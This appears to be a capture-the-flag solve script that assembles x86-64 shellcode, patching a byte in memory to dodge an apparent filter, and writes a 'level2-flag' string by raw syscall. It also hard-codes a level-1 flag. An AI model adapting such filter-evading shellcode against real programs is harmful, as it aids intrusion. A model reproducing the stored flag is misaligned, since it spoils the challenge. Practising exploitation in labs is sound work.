#!/usr/bin/env python3
from solve_levels import asm_bytes, run_shellcode

LEVEL1_FLAG = "FLAG-1Ql864uTj8pY2470t85VX42q1B"

sc = asm_bytes(
    """
    push 0x67616c
    mov rbx, 0x662c326c6576656c
    push rbx
    inc byte ptr [rsp+6]
    push 1
    pop rdi
    push rsp
    pop rsi
    push 16
    pop rdx
    push 1
    pop rax
    syscall
    """
)
print("len", len(sc), "hex", "".join(f"\\x{x:02x}" for x in sc))
out = run_shellcode("level2", LEVEL1_FLAG, sc)
print(repr(out))
print(out.decode("latin-1", errors="replace"))
